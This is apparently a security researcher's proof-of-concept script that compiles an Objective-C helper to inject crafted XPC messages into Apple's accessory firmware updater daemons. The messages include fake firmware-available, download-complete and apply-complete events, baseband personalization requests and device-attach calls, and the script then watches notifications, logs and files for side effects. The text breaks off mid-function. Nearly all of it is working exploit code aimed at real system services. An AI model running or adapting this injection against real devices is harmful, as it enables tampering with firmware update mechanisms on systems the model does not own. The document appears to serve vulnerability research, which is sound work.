#!/usr/bin/env python3
"""
uarp_poc.py — UARP Firmware Injection PoC with Side-Effect Observation
=======================================================================
Version 1.0.0 — zero external dependencies

CONTEXT
-------
Prior probing confirmed:
  - com.apple.accessoryupdater.observer    : all AUDaemonProtocol methods
    DELIVERED from uid=501, no entitlements
  - com.apple.MobileAccessoryUpdater       : same
  - didFind:updateAvailable:YES needsDownload:YES with crafted info dict
    containing assetID and firmwareVersion "99.0.0" : DELIVERED

QUESTION THIS SCRIPT ANSWERS
------------------------------
Did the daemon ACT on the injected events, or merely receive and discard?

INSTRUMENTATION STRATEGY
--------------------------
1. Set up Darwin notification listeners before any injection
2. Start log stream capture (daemon subprocess) before injection
3. Snapshot filesystem asset cache locations before injection
4. Send the highest-value injection sequences with delays between sends
5. Wait for observation window (notifications, log activity)
6. Snapshot filesystem after injection
7. Report: which notifications fired, what the daemon logged,
   whether any files appeared

INJECTION SEQUENCES (ordered by expected impact)
--------------------------------------------------
  SEQ A  didFind:YES needsDownload:YES — trigger download queue
  SEQ B  bbParameters_trigger — baseband re-personalization path
  SEQ C  deviceClassAttached (via defaultClient AUServiceProtocol)
  SEQ D  personalizationRequest with full stub vector
  SEQ E  Disconnect/reconnect cycle — accessoryDisconnected then
         wait, then didFind again — tests stateful transitions

OUTPUT
------
  ./logs/uarp_poc_<timestamp>.txt
  ./logs/uarp_poc_<timestamp>.json

Usage
-----
  python3 uarp_poc.py [--verbose] [--settle SECONDS] [--observe SECONDS]
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Optional

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

SCRIPT_VERSION = "1.0.0"
TIMESTAMP_FORMAT = "%Y%m%d_%H%M%S"
OUTPUT_DIR = Path.cwd() / "logs"

TARGET_OBSERVER = "com.apple.accessoryupdater.observer"
TARGET_MAU      = "com.apple.MobileAccessoryUpdater"
TARGET_CLIENT   = "com.apple.MobileAccessoryUpdater.defaultClient"

SETTLE_SECONDS  = 0.5
OBSERVE_SECONDS = 8.0   # how long to wait after each injection for side effects

# Darwin notifications to monitor
WATCH_NOTIFICATIONS = [
    "com.apple.fud.updateAvailable",
    "com.apple.fud.updateStarted",
    "com.apple.fud.updateCompleted",
    "com.apple.fud.updateFailed",
    "com.apple.fud.updateInterrupted",
    "com.apple.fud.updateResumed",
    "com.apple.accessoryUpdater.uarp.firmareUpdateApplied",
    "com.apple.accessoryUpdater.uarp.urgentFirmwareUpdateApplied",
    "com.apple.accessoryUpdater.uarp.periodicFirmwareCheck",
    "com.apple.accessoryUpdater.uarp.supportedAccessoriesMetadataAvailable",
    "com.apple.accessoryUpdater.uarp.attestationCertificatesAvailable",
    "com.apple.SoftwareUpdate.ExternalUpdateConsentReceived",
    "com.apple.uarp.disabledConsent.start",
    "com.apple.uarp.disabledConsent.complete",
    "com.apple.uarp.asset.personalization.complete",
]

# Filesystem locations to snapshot for changes
ASSET_PATHS = [
    "/var/db/UARP",
    "/var/MobileAsset",
    "/private/var/db/UARP",
    "/Library/Caches/com.apple.UARP",
    "/var/folders",   # checked via find, not direct ls
]

# Log subsystems to capture
LOG_SUBSYSTEMS = [
    "com.apple.MobileAccessoryUpdater",
    "com.apple.uarp",
    "com.apple.accessoryupdater",
]

# ---------------------------------------------------------------------------
# ObjC injection helper
# ---------------------------------------------------------------------------

OBJC_SOURCE = r"""
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <dlfcn.h>

static double g_settle_ms = 500.0;

static void emit(const char *svc, const char *seq_id,
                 const char *result, double elapsed_ms,
                 const char *detail) {
    printf("%s|%s|%s|%.0f|%s\n",
           svc, seq_id, result, elapsed_ms, detail);
    fflush(stdout);
}

typedef struct {
    BOOL   invalidated, interrupted;
    double elapsed_ms;
    dispatch_semaphore_t sem;
    NSDate *start;
} CS;

static void cs_reset(CS *cs) {
    cs->invalidated = cs->interrupted = NO;
    cs->elapsed_ms  = 0.0;
    cs->sem         = dispatch_semaphore_create(0);
    cs->start       = [NSDate date];
}

static NSXPCConnection *open_conn(const char *svc_cstr, CS *cs,
                                   Protocol *proto) {
    NSString *svc = [NSString stringWithUTF8String:svc_cstr];
    NSXPCConnection *conn =
        [[NSXPCConnection alloc] initWithMachServiceName:svc options:0];
    if (!conn) return nil;
    cs_reset(cs);
    conn.invalidationHandler = ^{
        cs->elapsed_ms  = -[cs->start timeIntervalSinceNow] * 1000.0;
        cs->invalidated = YES;
        dispatch_semaphore_signal(cs->sem);
    };
    conn.interruptionHandler = ^{
        cs->elapsed_ms  = -[cs->start timeIntervalSinceNow] * 1000.0;
        cs->interrupted = YES;
        dispatch_semaphore_signal(cs->sem);
    };
    if (proto)
        conn.remoteObjectInterface =
            [NSXPCInterface interfaceWithProtocol:proto];
    [conn resume];
    return conn;
}

static BOOL wait_ms(CS *cs, double ms) {
    dispatch_time_t t = dispatch_time(DISPATCH_TIME_NOW,
                                      (int64_t)(ms * NSEC_PER_MSEC));
    return dispatch_semaphore_wait(cs->sem, t) != 0;
}

static void close_conn(NSXPCConnection **c) {
    if (*c) { [*c invalidate]; *c = nil; }
    [NSThread sleepForTimeInterval:0.15];
}

/* ── Protocols ── */
@protocol AUDaemonProbe <NSObject>
@required
- (void)progress:(double)p;
- (void)accessoryDisconnected:(id)a;
- (void)log:(int)l format:(NSString *)f;
- (void)personalizationRequest:(id)r;
- (void)reportAnalytics:(id)a info:(id)i;
- (void)didApply:(BOOL)ok info:(id)i error:(id)e;
- (void)didBootstrap:(BOOL)ok info:(id)i error:(id)e;
- (void)didDownload:(BOOL)ok info:(id)i error:(id)e;
- (void)didFind:(BOOL)ok info:(id)i
  updateAvailable:(BOOL)avail needsDownload:(BOOL)needs error:(id)e;
- (void)didFinish:(BOOL)ok info:(id)i error:(id)e;
- (void)didPrepare:(BOOL)ok info:(id)i error:(id)e;
@optional
- (void)issueNotification:(id)n;
@end

@protocol AUServiceProbe <NSObject>
@required
- (void)queryDeviceList:(void(^)(id))reply;
- (void)personalizationResponse:(id)r response:(id)r2 status:(id)s;
- (void)deviceClassAttached:(id)cls options:(id)opts withReply:(void(^)(id))reply;
- (void)findFirmwareWithOptions:(id)opts remote:(BOOL)r;
- (void)downloadFirmwareWithOptions:(id)opts;
- (void)applyFirmwareWithOptions:(id)opts;
@end

/* ── Generic send helper ── */
#define SEND_VOID(proxy_expr, send_expr, seq_id) \
    do { \
        cs_reset(&cs); \
        NSDate *_t0 = [NSDate date]; \
        __block NSError *_xe = nil; \
        @try { \
            id _p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e){ \
                _xe = e; dispatch_semaphore_signal(cs.sem); }]; \
            send_expr; \
        } @catch(NSException *_ex) { \
            emit(svc, seq_id, "EXCEPTION", \
                 -[_t0 timeIntervalSinceNow]*1000.0, \
                 [[_ex reason] UTF8String]?:"?"); \
            break; \
        } \
        BOOL _a = wait_ms(&cs, g_settle_ms); \
        double _el = -[_t0 timeIntervalSinceNow]*1000.0; \
        if (!_a && (cs.invalidated||cs.interrupted)) { \
            emit(svc, seq_id, "DROPPED", cs.elapsed_ms, "dropped after send"); \
            goto seq_done; \
        } else if (_xe) { \
            emit(svc, seq_id, "XPC_ERROR", _el, \
                 [[_xe localizedDescription] UTF8String]?:"?"); \
        } else { \
            emit(svc, seq_id, "DELIVERED", _el, "accepted"); \
        } \
    } while(0)

static void run_sequences(const char *svc, Protocol *proto) {
    CS cs;

    /* ── SEQ A: didFind update_needs_download ── */
    {
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) { emit(svc,"SEQ_A","NO_SERVICE",0,""); goto a_done; }
        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc,"SEQ_A","DROPPED",cs.elapsed_ms,"on connect"); goto a_done; }
        emit(svc,"SEQ_A_connect","OPEN",
             -[cs.start timeIntervalSinceNow]*1000.0,"");

        /* A1: update available, needs download, nil info */
        SEND_VOID(, [(id<AUDaemonProbe>)_p
            didFind:YES info:nil updateAvailable:YES needsDownload:YES error:nil],
            "SEQ_A1_needsDownload_nil");

        /* A2: update available, needs download, crafted info with fake version */
        {
            NSDictionary *a2info = @{
                @"productGroup":    @"com.apple.accessory.pencil",
                @"assetID":         @"poc-asset-001",
                @"firmwareVersion": @"99.0.0",
                @"deviceClass":     @"Pencil",
            };
            SEND_VOID(, [(id<AUDaemonProbe>)_p
                didFind:YES info:a2info
                updateAvailable:YES needsDownload:YES error:nil],
                "SEQ_A2_needsDownload_crafted");
        }

        /* A3: followup — didDownload:YES to advance state machine */
        {
            NSDictionary *a3info = @{@"assetID":@"poc-asset-001",
                                     @"firmwareVersion":@"99.0.0"};
            SEND_VOID(, [(id<AUDaemonProbe>)_p
                didDownload:YES info:a3info error:nil],
                "SEQ_A3_didDownload_YES");
        }

        /* A4: didApply — attempt to advance past apply gate */
        {
            NSDictionary *a4info = @{@"assetID":@"poc-asset-001",
                                     @"firmwareVersion":@"99.0.0"};
            SEND_VOID(, [(id<AUDaemonProbe>)_p
                didApply:YES info:a4info error:nil],
                "SEQ_A4_didApply_YES");
        }

        close_conn(&conn);
    a_done:;
    }
    printf("---SEQ_SEP---\n"); fflush(stdout);
    [NSThread sleepForTimeInterval:1.0];  /* observation window */

    /* ── SEQ B: bbParameters baseband path ── */
    {
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) { emit(svc,"SEQ_B","NO_SERVICE",0,""); goto b_done; }
        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc,"SEQ_B","DROPPED",cs.elapsed_ms,"on connect"); goto b_done; }
        emit(svc,"SEQ_B_connect","OPEN",
             -[cs.start timeIntervalSinceNow]*1000.0,"");

        /* B1: personalizationRequest with bbParameters key */
        {
            NSDictionary *b1bb = @{@"chipid":@"0xDEAD", @"certid":@"0xBEEF"};
            NSDictionary *b1   = @{
                @"personalizationRequired":  @YES,
                @"bbParameters":             b1bb,
                @"personalizationRequestDict": @{},
            };
            SEND_VOID(, [(id<AUDaemonProbe>)_p personalizationRequest:b1],
                "SEQ_B1_bbParameters");
        }

        /* B2: personalizationRequest with AP parameters key */
        {
            NSDictionary *b2 = @{
                @"personalizationRequired":      @YES,
                @"apParameters":                 @{},
                @"bbParameters":                 @{},
                @"personalizationRequestDict":   @{},
                @"personalizationParameterDict": @{},
            };
            SEND_VOID(, [(id<AUDaemonProbe>)_p personalizationRequest:b2],
                "SEQ_B2_ap_bb_parameters");
        }

        close_conn(&conn);
    b_done:;
    }
    printf("---SEQ_SEP---\n"); fflush(stdout);
    [NSThread sleepForTimeInterval:1.0];

    /* ── SEQ C: Disconnect/reconnect state cycle ── */
    {
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) { emit(svc,"SEQ_C","NO_SERVICE",0,""); goto c_done; }
        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc,"SEQ_C","DROPPED",cs.elapsed_ms,"on connect"); goto c_done; }
        emit(svc,"SEQ_C_connect","OPEN",
             -[cs.start timeIntervalSinceNow]*1000.0,"");

        /* C1: disconnect a pencil */
        {
            NSDictionary *c1acc = @{
                @"productGroup": @"com.apple.accessory.pencil",
                @"deviceClass":  @"Pencil",
            };
            SEND_VOID(, [(id<AUDaemonProbe>)_p accessoryDisconnected:c1acc],
                "SEQ_C1_disconnect_pencil");
        }

        /* brief pause — let daemon process disconnect */
        [NSThread sleepForTimeInterval:0.3];

        /* C2: immediately find firmware available for the same device */
        {
            NSDictionary *c2info = @{
                @"productGroup":    @"com.apple.accessory.pencil",
                @"assetID":         @"poc-asset-002",
                @"firmwareVersion": @"99.0.0",
            };
            SEND_VOID(, [(id<AUDaemonProbe>)_p
                didFind:YES info:c2info
                updateAvailable:YES needsDownload:YES error:nil],
                "SEQ_C2_find_after_disconnect");
        }

        /* C3: progress injection — simulate ongoing update */
        SEND_VOID(, [(id<AUDaemonProbe>)_p progress:0.5],
            "SEQ_C3_progress_50pct");
        SEND_VOID(, [(id<AUDaemonProbe>)_p progress:1.0],
            "SEQ_C4_progress_100pct");

        close_conn(&conn);
    c_done:;
    }
    printf("---SEQ_SEP---\n"); fflush(stdout);
    [NSThread sleepForTimeInterval:1.0];

    /* ── SEQ D: defaultClient AUServiceProtocol device attach ── */
    {
        Protocol *svc_proto =
            NSProtocolFromString(@"AUServiceProtocol") ?: @protocol(AUServiceProbe);
        static const char *client = "com.apple.MobileAccessoryUpdater.defaultClient";
        NSXPCConnection *conn = open_conn(client, &cs, svc_proto);
        BOOL d_skip = NO;
        if (!conn) {
            emit(client,"SEQ_D","NO_SERVICE",0,"");
            d_skip = YES;
        }
        if (!d_skip && !wait_ms(&cs, g_settle_ms)) {
            emit(client,"SEQ_D","DROPPED",cs.elapsed_ms,"on connect");
            d_skip = YES;
        }
        if (!d_skip) {
            emit(client,"SEQ_D_connect","OPEN",
                 -[cs.start timeIntervalSinceNow]*1000.0,"");

            /* D1: deviceClassAttached with Pencil class */
            cs_reset(&cs);
            NSDate *_t0 = [NSDate date];
            __block id attach_reply = nil;
            __block NSError *_xe = nil;
            BOOL d1_done = NO;
            @try {
                id<AUServiceProbe> _p =
                    [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                        _xe = e;
                        dispatch_semaphore_signal(cs.sem);
                    }];
                NSDictionary *d1opts = @{@"productGroup": @"com.apple.accessory.pencil"};
                [_p deviceClassAttached:@"Pencil"
                                options:d1opts
                              withReply:^(id r){
                                  attach_reply = r;
                                  dispatch_semaphore_signal(cs.sem);
                              }];
                d1_done = YES;
            } @catch(NSException *_ex) {
                emit(client,"SEQ_D1_deviceClassAttached","EXCEPTION",
                     -[_t0 timeIntervalSinceNow]*1000.0,
                     [[_ex reason] UTF8String]?:"?");
            }
            if (d1_done) {
                dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
                    (int64_t)(3000.0 * NSEC_PER_MSEC));
                long fired = dispatch_semaphore_wait(cs.sem, dl);
                double el  = -[_t0 timeIntervalSinceNow]*1000.0;
                if (!fired) {
                    const char *r =
                        (cs.invalidated||cs.interrupted) ? "DROPPED" :
                        _xe ? "XPC_ERROR" : "REPLY_RECEIVED";
                    NSString *d = _xe ? [_xe localizedDescription] :
                        attach_reply ?
                        [NSString stringWithFormat:@"REPLY: %@", attach_reply] :
                        @"reply_nil";
                    emit(client,"SEQ_D1_deviceClassAttached", r, el,
                         [d UTF8String]);
                } else {
                    emit(client,"SEQ_D1_deviceClassAttached","TIMEOUT_ALIVE",
                         el, "no reply - queued?");
                }
            }

            /* D2: findFirmwareWithOptions — trigger firmware search */
            {
                NSDictionary *d2opts = @{
                    @"deviceClass":  @"Pencil",
                    @"productGroup": @"com.apple.accessory.pencil",
                };
                SEND_VOID(, [(id<AUServiceProbe>)_p
                    findFirmwareWithOptions:d2opts remote:YES],
                    "SEQ_D2_findFirmware_remote");
            }
        }
        close_conn(&conn);
    d_done:;
    }
    printf("---SEQ_SEP---\n"); fflush(stdout);

seq_done:;
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        if (argc < 4) {
            fprintf(stderr,
                "Usage: %s <settle_ms> <observer_svc> <mau_svc>\n",
                argv[0]);
            return 1;
        }
        g_settle_ms = atof(argv[1]);

        /* Load framework */
        const char *fw =
            "/System/Library/PrivateFrameworks/"
            "MobileAccessoryUpdater.framework/"
            "MobileAccessoryUpdater";
        void *h = dlopen(fw, RTLD_NOW | RTLD_GLOBAL);
        fprintf(stderr, "[fw] %s\n", h ? "loaded" : dlerror());

        Protocol *proto =
            NSProtocolFromString(@"AUDaemonProtocol")
         ?: @protocol(AUDaemonProbe);
        fprintf(stderr, "[proto] AUDaemonProtocol %s\n",
                proto ? "from runtime" : "from local def");

        /* Run on observer */
        fprintf(stderr, "\n[target] %s\n", argv[2]);
        run_sequences(argv[2], proto);

        printf("===TARGET_SEP===\n"); fflush(stdout);

        /* Run on MobileAccessoryUpdater */
        fprintf(stderr, "\n[target] %s\n", argv[3]);
        run_sequences(argv[3], proto);
    }
    return 0;
}
"""

# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class InjectionResult:
    service: str
    sequence: str
    result: str = "UNKNOWN"
    elapsed_ms: float = 0.0
    detail: str = ""


@dataclass
class SideEffect:
    kind: str          # "notification", "log", "filesystem"
    timestamp: str
    value: str


@dataclass
class PoCReport:
    script_version: str = SCRIPT_VERSION
    timestamp: str = ""
    hostname: str = ""
    os_version: str = ""
    hw_model: str = ""
    uid: int = 0
    euid: int = 0
    pre_snapshot: dict = field(default_factory=dict)
    post_snapshot: dict = field(default_factory=dict)
    injection_results: list[InjectionResult] = field(default_factory=list)
    side_effects: list[SideEffect] = field(default_factory=list)
    daemon_logs: list[str] = field(default_factory=list)
    notifications_fired: list[str] = field(default_factory=list)
    summary: dict = field(default_factory=dict)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def run(args: list[str], timeout: float = 30.0,
        input_text: Optional[str] = None) -> tuple[int, str, str]:
    try:
        r = subprocess.run(
            args, capture_output=True, text=True,
            timeout=timeout, input=input_text,
        )
        return r.returncode, r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        return -1, "", f"timeout after {timeout}s"
    except FileNotFoundError:
        return -1, "", f"not found: {args[0]}"
    except Exception as e:
        return -1, "", str(e)


def banner(text: str) -> str:
    line = "=" * 70
    return f"\n{line}\n  {text}\n{line}"


def log(msg: str, v: bool = False, verbose: bool = False) -> None:
    if v and not verbose:
        return
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"[{ts}] {msg}")


def compile_helper(src: str, out_path: str) -> tuple[bool, str]:
    with tempfile.NamedTemporaryFile(suffix=".m", mode="w", delete=False) as f:
        f.write(src)
        src_path = f.name
    rc, _, stderr = run(
        ["clang", "-fobjc-arc", "-framework", "Foundation",
         "-O0", "-o", out_path, src_path],
        timeout=30.0,
    )
    os.unlink(src_path)
    return (rc == 0), stderr.strip()


def sysinfo() -> dict[str, str]:
    info: dict[str, str] = {}
    for cmd, key in [
        (["sw_vers", "-productVersion"], "os_version"),
        (["hostname"], "hostname"),
        (["sysctl", "-n", "hw.model"], "hw_model"),
    ]:
        rc, out, _ = run(cmd, timeout=5.0)
        info[key] = out.strip() if rc == 0 else "unknown"
    return info


def parse_injection_output(stdout: str) -> list[InjectionResult]:
    results: list[InjectionResult] = []
    for line in stdout.splitlines():
        if line.startswith("---") or line.startswith("==="):
            continue
        parts = line.split("|", 4)
        if len(parts) < 5:
            continue
        svc, seq, result, elapsed_str, detail = parts
        try:
            elapsed = float(elapsed_str)
        except ValueError:
            elapsed = 0.0
        results.append(InjectionResult(
            service=svc.strip(),
            sequence=seq.strip(),
            result=result.strip(),
            elapsed_ms=elapsed,
            detail=detail.strip(),
        ))
    return results


# ---------------------------------------------------------------------------
# Filesystem snapshot
# ---------------------------------------------------------------------------

def filesystem_snapshot() -> dict:
    """Snapshot UARP-related filesystem locations."""
    snapshot: dict[str, list[str]] = {}

    # Direct directory listings
    direct_paths = [
        "/var/db/UARP",
        "/private/var/db/UARP",
        "/Library/Caches/com.apple.UARP",
        "/var/MobileAsset",
    ]
    for path in direct_paths:
        p = Path(path)
        if p.exists():
            try:
                entries = [
                    f"{e.name}  {e.stat().st_size}B  "
                    f"{datetime.fromtimestamp(e.stat().st_mtime).strftime('%H:%M:%S')}"
                    for e in sorted(p.iterdir())
                ]
                snapshot[path] = entries
            except PermissionError:
                snapshot[path] = ["[permission denied]"]
            except Exception as e:
                snapshot[path] = [f"[error: {e}]"]
        else:
            snapshot[path] = ["[not found]"]

    # Find in /var/folders for UARP files
    rc, stdout, _ = run(
        ["find", "/var/folders", "-maxdepth", "6",
         "(", "-name", "*.uarp", "-o",
              "-name", "*UARP*", "-o",
              "-name", "*accessoryupdat*", "-o",
              "-name", "*fud*",
         ")", "-not", "-path", "*/T/*"],
        timeout=10.0,
    )
    snapshot["/var/folders (UARP files)"] = (
        stdout.strip().splitlines()[:30] if rc == 0 else ["[find failed]"]
    )

    # Find recently modified MobileAsset content
    rc, stdout, _ = run(
        ["find", "/var/MobileAsset", "-maxdepth", "4",
         "-newer", "/tmp", "-not", "-path", "*/T/*"],
        timeout=10.0,
    )
    snapshot["/var/MobileAsset (recent)"] = (
        stdout.strip().splitlines()[:20] if rc == 0 else ["[not accessible]"]
    )

    return snapshot


def snapshot_diff(before: dict, after: dict) -> list[str]:
    """Return list of changes between two filesystem snapshots."""
    changes: list[str] = []
    all_keys = set(before.keys()) | set(after.keys())
    for key in sorted(all_keys):
        b = set(before.get(key, []))
        a = set(after.get(key, []))
        new_items = a - b
        del_items = b - a
        for item in sorted(new_items):
            changes.append(f"NEW    [{key}]  {item}")
        for item in sorted(del_items):
            changes.append(f"GONE   [{key}]  {item}")
    return changes


# ---------------------------------------------------------------------------
# Notification monitor (background thread using notifyutil -w)
# ---------------------------------------------------------------------------

class NotificationMonitor:
    def __init__(self, notifications: list[str]):
        self.notifications = notifications
        self.fired: list[tuple[str, str]] = []  # (timestamp, name)
        self._proc: Optional[subprocess.Popen] = None
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()

    def start(self) -> bool:
        """Start background notifyutil -w monitor."""
        try:
            self._proc = subprocess.Popen(
                ["notifyutil", "-w"] + self.notifications,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                text=True,
            )
            self._thread = threading.Thread(
                target=self._reader, daemon=True
            )
            self._thread.start()
            return True
        except Exception as e:
            return False

    def _reader(self) -> None:
        if self._proc is None or self._proc.stdout is None:
            return
        for line in self._proc.stdout:
            if self._stop.is_set():
                break
            line = line.strip()
            if line:
                ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
                self.fired.append((ts, line))

    def stop(self) -> None:
        self._stop.set()
        if self._proc:
            try:
                self._proc.terminate()
            except Exception:
                pass


# ---------------------------------------------------------------------------
# Daemon log capture
# ---------------------------------------------------------------------------

def capture_daemon_logs(start_time: str, end_time: str) -> list[str]:
    """Pull daemon logs for the injection window."""
    predicate = (
        'subsystem CONTAINS "uarp" OR '
        'subsystem CONTAINS "accessoryupdat" OR '
        'subsystem CONTAINS "MobileAccessoryUpdater" OR '
        'process == "accessoryupdaterd" OR '
        'process == "uarpd" OR '
        'process == "uarpassetmanagerd"'
    )
    rc, stdout, stderr = run(
        ["log", "show",
         "--predicate", predicate,
         "--start", start_time,
         "--end", end_time,
         "--info",
         "--style", "compact"],
        timeout=30.0,
    )
    if rc != 0:
        return [f"[log show failed: {stderr.strip()[:80]}]"]
    lines = [l for l in stdout.splitlines() if l.strip()]
    return lines[:200]  # cap at 200 lines


# ---------------------------------------------------------------------------
# Main probe
# ---------------------------------------------------------------------------

def run_poc(
    settle_seconds: float,
    observe_seconds: float,
    verbose: bool,
) -> PoCReport:
    report = PoCReport(
        timestamp=datetime.now().isoformat(),
        uid=os.getuid(),
        euid=os.geteuid(),
    )
    si = sysinfo()
    report.hostname   = si["hostname"]
    report.os_version = si["os_version"]
    report.hw_model   = si["hw_model"]

    # Compile helper
    with tempfile.NamedTemporaryFile(suffix="_poc", delete=False) as f:
        helper_path = f.name

    log("  Compiling injection helper...")
    ok, err = compile_helper(OBJC_SOURCE, helper_path)
    if not ok:
        log(f"  COMPILE ERROR:\n{err}")
        try:
            os.unlink(helper_path)
        except OSError:
            pass
        return report
    log("  Compiled OK.")

    # Pre-injection snapshot
    log(banner("Pre-Injection Filesystem Snapshot"))
    report.pre_snapshot = filesystem_snapshot()
    for path, entries in report.pre_snapshot.items():
        if entries and entries != ["[not found]"] and entries != ["[not accessible]"]:
            log(f"  {path}  ({len(entries)} entries)")
            for e in entries[:5]:
                log(f"    {e}", v=True, verbose=verbose)

    # Start notification monitor
    log(banner("Starting Notification Monitor"))
    monitor = NotificationMonitor(WATCH_NOTIFICATIONS)
    if monitor.start():
        log(f"  Monitoring {len(WATCH_NOTIFICATIONS)} notifications")
    else:
        log("  WARNING: notifyutil monitor failed to start")

    # Brief settle to let monitor stabilise
    time.sleep(0.5)

    injection_start_dt = datetime.now()
    injection_start_str = injection_start_dt.strftime("%Y-%m-%d %H:%M:%S")
    log(f"\n  Injection start: {injection_start_str}")

    # Run injection sequences
    log(banner("Running Injection Sequences"))
    settle_ms = int(settle_seconds * 1000)
    wall_est  = 4 * (settle_seconds + 0.5) * 10 + 10
    log(f"  Sequences: A(firmware), B(bbParams), C(disconnect/reconnect), D(service)")
    log(f"  Estimated: ~{wall_est:.0f}s")
    log(f"  Targets: {TARGET_OBSERVER}  |  {TARGET_MAU}\n")

    rc, stdout, stderr = run(
        [helper_path, str(settle_ms), TARGET_OBSERVER, TARGET_MAU],
        timeout=wall_est + 60.0,
    )

    if stderr.strip():
        for line in stderr.strip().splitlines():
            log(f"  [helper] {line}", v=True, verbose=verbose)

    report.injection_results = parse_injection_output(stdout)

    # Display results as they're parsed
    current_seq: Optional[str] = None
    for r in report.injection_results:
        if r.sequence != current_seq:
            current_seq = r.sequence
        indicator = {
            "DELIVERED":      "DELIVERED   <- accepted",
            "XPC_ERROR":      "XPC_ERROR   <- dispatched, error",
            "REPLY_RECEIVED": "REPLY       <- daemon responded",
            "TIMEOUT_ALIVE":  "TIMEOUT     <- alive, pending",
            "DROPPED":        "DROPPED",
            "EXCEPTION":      "EXCEPTION",
            "OPEN":           "OPEN",
            "NO_SERVICE":     "NO_SERVICE",
        }.get(r.result, r.result)
        log(f"  [{r.service.split('.')[-1]:20s}]  "
            f"{r.sequence:38s}  {indicator}")
        if r.detail and verbose and r.result not in ("OPEN", "DELIVERED"):
            log(f"    {r.detail[:100]}")

    try:
        os.unlink(helper_path)
    except OSError:
        pass

    # Wait for observation window
    log(f"\n  Waiting {observe_seconds}s for side effects...")
    time.sleep(observe_seconds)

    injection_end_dt  = datetime.now()
    injection_end_str = injection_end_dt.strftime("%Y-%m-%d %H:%M:%S")

    # Stop notification monitor and collect
    monitor.stop()
    report.notifications_fired = [
        f"{ts}  {name}" for ts, name in monitor.fired
    ]
    if report.notifications_fired:
        log(banner("NOTIFICATIONS FIRED DURING INJECTION"))
        for n in report.notifications_fired:
            log(f"  FIRED  {n}")
    else:
        log(banner("Notifications"))
        log("  None fired during injection + observation window.")

    # Capture daemon logs
    log(banner("Daemon Log Activity During Injection"))
    report.daemon_logs = capture_daemon_logs(
        injection_start_str, injection_end_str
    )
    if report.daemon_logs and report.daemon_logs != ["[log show failed]"]:
        log(f"  {len(report.daemon_logs)} log lines captured")
        for line in report.daemon_logs[:30]:
            log(f"  {line}", v=True, verbose=verbose)
        if not verbose:
            log(f"  (use --verbose to print all; full log in report file)")
    else:
        log("  No daemon log activity captured.")
        log("  (private logging may require: sudo log config --subsystem "
            "com.apple.MobileAccessoryUpdater --mode level:debug)")

    # Post-injection snapshot
    log(banner("Post-Injection Filesystem Snapshot"))
    report.post_snapshot = filesystem_snapshot()
    changes = snapshot_diff(report.pre_snapshot, report.post_snapshot)
    if changes:
        log(f"  FILESYSTEM CHANGES DETECTED ({len(changes)}):")
        for c in changes:
            log(f"    {c}")
    else:
        log("  No filesystem changes detected in monitored paths.")

    # Build summary
    delivered = [r for r in report.injection_results if r.result == "DELIVERED"]
    xpc_errors = [r for r in report.injection_results if r.result == "XPC_ERROR"]
    replies = [r for r in report.injection_results if r.result == "REPLY_RECEIVED"]
    timeouts = [r for r in report.injection_results if r.result == "TIMEOUT_ALIVE"]

    findings: list[str] = []

    if report.notifications_fired:
        findings.append(
            f"NOTIFICATIONS FIRED: {len(report.notifications_fired)} — "
            f"daemon acted on injected events"
        )
        for n in report.notifications_fired:
            findings.append(f"  notification: {n}")

    if changes:
        findings.append(
            f"FILESYSTEM CHANGES: {len(changes)} — "
            f"daemon wrote files in response to injection"
        )
        for c in changes[:5]:
            findings.append(f"  {c}")

    if report.daemon_logs and len(report.daemon_logs) > 2:
        findings.append(
            f"DAEMON LOG ACTIVITY: {len(report.daemon_logs)} lines — "
            f"see full log in report"
        )

    fw_inject_delivered = [
        r for r in delivered
        if "SEQ_A" in r.sequence or "SEQ_C2" in r.sequence
    ]
    if fw_inject_delivered:
        findings.append(
            f"FIRMWARE INJECTION DELIVERED: "
            f"{', '.join(r.sequence for r in fw_inject_delivered)}"
        )

    if any("SEQ_A3" in r.sequence and r.result == "DELIVERED"
           for r in report.injection_results):
        findings.append(
            "STATE MACHINE ADVANCE: didDownload:YES accepted — "
            "daemon accepted fake download completion"
        )

    if any("SEQ_A4" in r.sequence and r.result == "DELIVERED"
           for r in report.injection_results):
        findings.append(
            "STATE MACHINE ADVANCE: didApply:YES accepted — "
            "daemon accepted fake firmware apply"
        )

    for r in replies:
        findings.append(
            f"REPLY_RECEIVED: {r.service} / {r.sequence}: {r.detail[:80]}"
        )

    for r in timeouts:
        findings.append(
            f"TIMEOUT_ALIVE (reply pending?): {r.service} / {r.sequence}"
        )

    if not findings:
        findings.append(
            "No observable side effects detected — "
            "observer endpoint may be a read-only callback sink. "
            "Recommend checking daemon logs with elevated log level."
        )

    report.summary = {
        "delivered":        len(delivered),
        "xpc_error":        len(xpc_errors),
        "reply_received":   len(replies),
        "timeout_alive":    len(timeouts),
        "notifications_fired": len(report.notifications_fired),
        "filesystem_changes":  len(changes),
        "daemon_log_lines":    len(report.daemon_logs),
        "priority_findings":   findings,
    }

    return report


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

def write_reports(report: PoCReport, out_dir: Path) -> tuple[Path, Path]:
    ts        = datetime.now().strftime(TIMESTAMP_FORMAT)
    txt_path  = out_dir / f"uarp_poc_{ts}.txt"
    json_path = out_dir / f"uarp_poc_{ts}.json"
    sep = "=" * 70

    lines = [
